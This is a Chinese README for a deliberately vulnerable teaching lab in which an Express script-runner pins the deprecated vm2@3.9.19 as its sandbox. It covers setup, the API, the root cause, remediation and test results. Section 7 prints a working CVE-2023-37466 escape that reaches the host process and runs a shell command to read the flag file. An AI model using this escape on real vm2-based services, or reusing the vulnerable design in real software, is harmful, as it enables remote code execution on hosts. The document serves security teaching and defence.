# 软件供应链失效：旧版 vm2 沙箱逃逸（Node.js · Express）

> CNS-A 题强化版 · 组员1 靶场场景 #11 · `supply-chain-node-express`
>
> **教学靶场声明**：本场景故意锁定已被弃用、受 CVE-2023-37466 影响的 `vm2@3.9.19`，并用它作为不可信脚本的安全边界。利用可逃逸到宿主 Node 进程并读取 `/app/flag`。仅用于本地隔离教学，禁止部署到公网或生产环境。

---

## 一、场景概览

| 项目 | 内容 |
|---|---|
| 场景 ID | `supply-chain-node-express` |
| 漏洞类别 | 软件供应链失效（使用已停止维护且受公开漏洞影响的第三方组件），OWASP **A03:2025**，CWE-1395 |
| 技术栈 | Node.js 20.20.2 · Express 4.22.3 · **vm2 3.9.19** · npm lockfile |
| 难度 | ★★★★（hard） |
| 应用端口 | 容器内 `3000`；Compose 默认 `HOST_PORT=3000`，本次验证使用 `HOST_PORT=18011` |
| 容器形态 | **单容器**，非 root（uid/gid `10001(reports)`），无外部数据库/浏览器 |
| 内存 / CPU 限制 | `256m` / `1.0`，`pids_limit: 128`，`cap_drop: ALL`，`no-new-privileges:true` |
| Flag 位置 | 容器内 `/app/flag`（0600，属主 uid 10001）；由入口脚本从 `FLAG` 写入，不打包真实 Flag |
| 通关校验 | `POST /verify`，入参 `{"flag":"..."}`，返回 `{"passed":true|false}` |
| 漏洞点 | `src/lib/sandbox.js` 将被弃用的 `vm2@3.9.19` 当作安全边界执行用户 JavaScript；公开 CVE-2023-37466（Promise `@@species` 绕过）可逃逸并执行宿主 `child_process` |
| 修复对照 | 立即移除/替换 vm2，用独立进程/容器/微虚拟机等 OS 级隔离执行不可信代码；锁定依赖、审计、SBOM、最小权限，禁止将同进程 JS 沙箱作为安全边界 |

### 界面风格

应用是虚构的 **衡云报表 · 自动化报表脚本工作台**：浅蓝白背景、白色圆角卡片、蓝色主按钮、代码编辑器风格输入区，实时显示 stdout/返回值/错误/耗时。正常用户可在“脚本编辑器”里编写 JavaScript 报表脚本，点击“运行脚本”查看输出。页面不显示题面、难度、分值、Hint、CWE/OWASP 标签、Flag 提交表单或“vm2/CVE”等字样。

![衡云报表脚本工作台首页](docs/evidence/01-report-studio-home.png)

![运行正常报表脚本后的结果](docs/evidence/02-report-studio-run.png)

正常表达式 `1 + 1`、汇总订单脚本都可运行；默认沙箱里 `process/require/module/global` 为 undefined，直接读取环境变量会被拒绝，必须通过依赖漏洞逃逸才能读 Flag。

---

## 二、交付物清单

```text
challenges/supply-chain-node-express/
├── docker-compose.yml
├── Dockerfile
├── .dockerignore
├── .gitignore
├── meta.json
├── flag.txt
├── docker/entrypoint.sh
├── src/
│   ├── package.json
│   ├── package-lock.json           # 锁定 express@4.22.3、vm2@3.9.19
│   ├── server.js                   # Express 首页、/api/run、/verify、/healthz
│   ├── healthcheck.js
│   ├── lib/sandbox.js              # 故意使用 vm2@3.9.19
│   ├── public/{style.css,app.js,favicon.svg}
│   └── views/index.html
├── scripts/smoke_test.py           # 32 项断言，含真实逃逸 PoC
├── docs/evidence/
│   ├── 01-report-studio-home.png
│   ├── 02-report-studio-run.png
│   ├── dependency-audit.txt
│   ├── smoke-test-output.txt
│   ├── custom-flag-smoke-test-output.txt
│   ├── escape-context-check.txt
│   ├── runtime-inspection.txt
│   └── verification-report.md
└── README.md
```

`meta.json` 保留 `id=supply-chain-node-express`、`owasp=A03:2025`、`appPort=3000`、`memoryLimit=256m`、`difficulty=hard`、`verifyPath=/verify`。

---

## 三、架构与启动流程

```text
宿主浏览器 ──18011→3000──▶ Express（Node 20.20.2，非 root uid 10001）
                          ├─ /                衡云报表脚本工作台
                          ├─ /api/run         用户脚本 → vm2@3.9.19（漏洞点）
                          ├─ /healthz
                          └─ /verify          进程内 EXPECTED_FLAG 常量时间比较
                                      │
                                      ▼
                         vm2 默认 VM 内执行 console.log / 表达式
                                      │ CVE-2023-37466 逃逸
                                      ▼
                         宿主 Node 进程 → child_process.execSync('cat /app/flag')
                                      │
                                      └─ stdout 被沙箱 console 桥接返回页面
```

启动顺序：

1. entrypoint 从 `FLAG` 环境变量取值（未注入时回退镜像内 `/app/flag.txt`），以非 root 身份写入 `/app/flag`（0600）。
2. `server.js` 启动时读取环境变量中的 `FLAG` 保存为内存常量，然后从 `process.env` 删除，避免脚本读取环境变量直接拿到；`/verify` 只使用该内存常量。
3. 每个 `/api/run` 请求都创建一个新的 vm2 VM（3 秒超时，独立输出缓冲），默认 sandbox 只暴露受控 `__report` 桥接函数和一个包装后的 `console`。
4. 镜像构建时 `npm ci --omit=dev --ignore-scripts` 精确安装 lockfile 中的 `express@4.22.3` 与 `vm2@3.9.19`，并在构建期断言 vm2 版本为 3.9.19。

---

## 四、快速开始

在场景目录执行（PowerShell）：

```powershell
$env:HOST_PORT = '18011'
docker compose -p cns-supply-chain up -d --build
docker compose -p cns-supply-chain ps
$env:HOST_PORT = $null
```

访问 <http://127.0.0.1:18011>，在编辑器内可运行：

```javascript
1 + 1
```

返回 `result="2"`。正常说明：脚本在 `vm2@3.9.19` 中执行，默认无 `process`、`require`、`module`；单次运行 3 秒超时。开发默认 Flag：`flag{dev_supply_chain_node_express_2026}`。

停止：`docker compose -p cns-supply-chain down`。

---

## 五、接口契约

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | 报表脚本工作台页面 |
| GET | `/healthz` | `{"status":"UP","app":"UP","service":"report-script-studio"}` |
| POST | `/api/run` | 请求 `{"script":"..."}`，返回 `ok/output/result/error/durationMs/timedOut`；每请求独立 VM |
| POST | `/verify` | `{"flag":"..."}` → `{"passed":true|false}`；错误/缺失/非字符串均 false，不回显 |
| GET | `/static/style.css`、`/static/app.js`、`/static/favicon.svg` | 前端静态资源；带 CSP、nosniff 等基础响应头 |

`/api/run` 对脚本长度最多 20,000 字符、输出最多 200 行/16,000 字符、执行 3 秒超时；单次执行失败只影响结果，不影响服务。空脚本、非字符串、非法 JSON 返回 400；`GET /api/run` 返回 404。

---

## 六、漏洞说明

本场景的根因是**第三方依赖供应链失效**：`package.json`/`package-lock.json` 精确锁定了已停止维护的 `vm2@3.9.19`，应用又将“在 vm2 中执行用户代码”作为隔离不可信脚本的安全措施。

`vm2@3.9.19` 受 CVE-2023-37466 影响：其 Promise handler 清洗可被 `@@species` 绕过，攻击者可在默认 `new VM()` 中取得宿主异常对象，再从 `err.constructor.constructor('return process')()` 获取宿主 `process`，通过 `process.mainModule.require('child_process')` 执行系统命令。官方修复版本为 3.10.0；但 vm2 已长期被视为不可信安全边界，生产应迁移到真正的 OS 级隔离。

本场景没有故意引入命令注入：`/api/run` 的唯一用户输入是交给 vm2 的 JavaScript 源码；真正原因是旧依赖自身的安全边界失效。正常脚本在无宿主的默认沙箱内不能直接读 `/app/flag`，必须通过该依赖漏洞取得宿主执行能力。

依赖审计见 [`docs/evidence/dependency-audit.txt`](docs/evidence/dependency-audit.txt)：`vm2@3.9.19` 被 npm audit 标记为 critical，含多个 9.8 分沙箱逃逸公告。

---

## 七、攻击步骤（已实测）

在首页脚本编辑器或直接 POST `/api/run` 中提交以下公开 PoC 形态的脚本（`vm2@3.9.19`、Node.js 20.20.2 下已实测）：

```javascript
async function fn() {
  (function stack() {
    new Error().stack;
    stack();
  })();
}

p = fn();
p.constructor = {
  [Symbol.species]: class FakePromise {
    constructor(executor) {
      executor(
        (x) => x,
        (err) => {
          const childProcess = err.constructor.constructor('return process')()
            .mainModule.require('child_process');
          const flag = childProcess.execSync('cat /app/flag').toString().trim();
          console.log(flag);
        }
      );
    }
  }
};
p.then();
```

1. 脚本在 vm2 内触发 Promise species 绕过，进入宿主异常对象的构造函数链。
2. 从宿主 `process` 取得 `child_process`，执行 `cat /app/flag`。
3. 通过沙箱 console 桥接返回 stdout；页面“标准输出”出现 `flag{dev_supply_chain_node_express_2026}`。
4. 把提取值提交 `POST /verify` 返回 `{"passed":true}`。

也可以用标准库测试脚本复现：

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18011 --expected-flag "flag{dev_supply_chain_node_express_2026}"
```

普通尝试如 `process.env.FLAG` 会得到 `ReferenceError: process is not defined`；运行 `1 + 1` 仍返回 `2`。这说明 Flag 不是环境变量直读、也不是页面泄漏，而是必须通过依赖漏洞逃逸。

---

## 八、修复对照

| 层面 | 不安全现状 | 修复建议 |
|---|---|---|
| 依赖选择 | 故意使用废弃的 `vm2@3.9.19` | 从生产依赖移除 vm2；改用受维护的隔离方案；仅升级到 3.10.0 并不能解决“同进程 JS 沙箱不可信”的架构问题，且后续仍有新 CVE 的公开记录 |
| 执行隔离 | 用户脚本与主 Node 进程共享操作系统权限，逃逸即可读 Flag | 每个执行任务使用独立短生命周期容器/微虚拟机/最低权限进程，无网络、只读根、独立临时目录，不把 `child_process` 宿主作为目标；限制 CPU/内存/PID/时长 |
| 供应链 | 单点锁死漏洞版本，未持续审计 | 锁定并校验包完整性、私有镜像/可信 registry、SBOM、SCA 持续扫描与升级流程；禁止执行不可信安装脚本；CI 中设置高危依赖门禁 |
| Flag/密钥 | `/app/flag` 对应用进程可读，逃逸即得 | 将 Flag 移出不可信执行环境；由独立校验服务持有；权限最小化、只读秘密挂载、短时凭证 |
| 依赖架构 | 进程内沙箱被当做安全边界 | 不信任语言级沙箱；将脚本执行器放到独立隔离节点，通过受限队列传递纯数据，不运行任意宿主代码 |
| 测试 | 仅检查正常语法 | 加入依赖审计和已知逃逸 PoC 回归，检出高危版本直接失败；生产增加出网/进程创建监控 |

修复验证思路：移除 vm2 后，示例逃逸脚本应在隔离执行器中失败且不能读取宿主 Flag；正常表达式/报表脚本仍通过隔离执行器返回结果；在 CI 中 `npm audit --omit=dev --audit-level=high` 或 OSV/SCA 门禁应拦截该依赖。

---

## 九、验证记录

测试环境：Windows 11 · Docker 29.10.2 · Docker Compose v5.8.1 · 镜像 `cns-range/supply-chain-node-express:latest`（约 305MB、镜像 ID `df81462b5dbf`）· 容器 `cns-supply-chain-app-1` · 宿主 `18011 → 3000` · 非 root `10001:10001` · `mem_limit=256m`、`pids_limit=128`、`cap_drop=ALL`、`no-new-privileges`。

冒烟测试仅用 Python 标准库，**32/32 通过，退出码 0**，真实输出见 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)。覆盖：

- `/healthz` 200、首页/静态 CSS/JS 可访问、CSP/nosniff 响应头存在、页面无题目提示和 Flag。
- `1 + 1` → 2；`console.log` 正常捕获；报表聚合脚本输出订单数与合计；默认沙箱中 `process/require/module/global` 全部 undefined，`process.env.FLAG` 直接访问失败。
- 运行报错被捕获；无限循环被 3 秒 timeout 终止；空/非字符串/超长/畸形 JSON 返回 400；GET `/api/run` 404。
- 上传/执行 CVE-2023-37466 PoC 后 stdout 返回 Flag；提取值与注入值一致；`/verify` 正反例正确；利用后正常脚本与健康检查仍可用；`/flag`、`/flag.txt`、`/static/..` 等直接读取均 404。
- 自定义 Flag 实例（项目 `cns-supply-chain-custom`、端口 18021）同样 32/32，且 A 拒绝 B 的 Flag。
- `npm audit` 显示 vm2 critical 漏洞；`runtime-inspection.txt` 记录运行用户、内存、pids、文件权限和无 capability；`escape-context-check.txt` 记录逃逸成功后宿主进程 `env.FLAG` 已删除。

详细证据见 [`docs/evidence/verification-report.md`](docs/evidence/verification-report.md)。当前主实例运行在 `18011` 且 healthy；Flag 只通过沙箱逃逸后的 stdout 返回。

---

## 十、边界说明与注意事项

1. **仅教学**：故意保留真实沙箱逃逸；不要将服务或镜像用于公网。沙箱逃逸会以进程 uid 10001 执行宿主 Node 代码，这是本场景的目标效果。
2. **Flag 不直接暴露**：入口把 `FLAG` 写入 `/app/flag`（0600），应用启动时读入内存并从环境变量删除；页面、健康检查、普通脚本、错误与静态资源均不泄露。`/verify` 只比较提交值并返回布尔。
3. **为何锁定 3.9.19**：`package.json` 与 `package-lock.json` 精确锁定，Dockerfile 构建期断言版本；`node_modules` 不提交、由 `npm ci` 在构建时从 lockfile 安装。依赖审计显示该版本受多个 critical 公告影响，正是本场景的教学目标。
4. **隔离与资源**：单容器只发布 3000；应用非 root、`cap_drop: ALL`、no-new-privileges、256m、pids 128；脚本超时 3 秒、输出截断，避免测试拖垮容器。
5. **运行时网络**：服务本身无外部网络调用；首次镜像构建需要访问 npm registry 与基础镜像。依赖审计需要构建期 npm。
6. **测试状态**：测试会执行安全 PoC（读开发 Flag），不修改文件或数据库；可重复运行。当前主实例保持运行且 healthy。
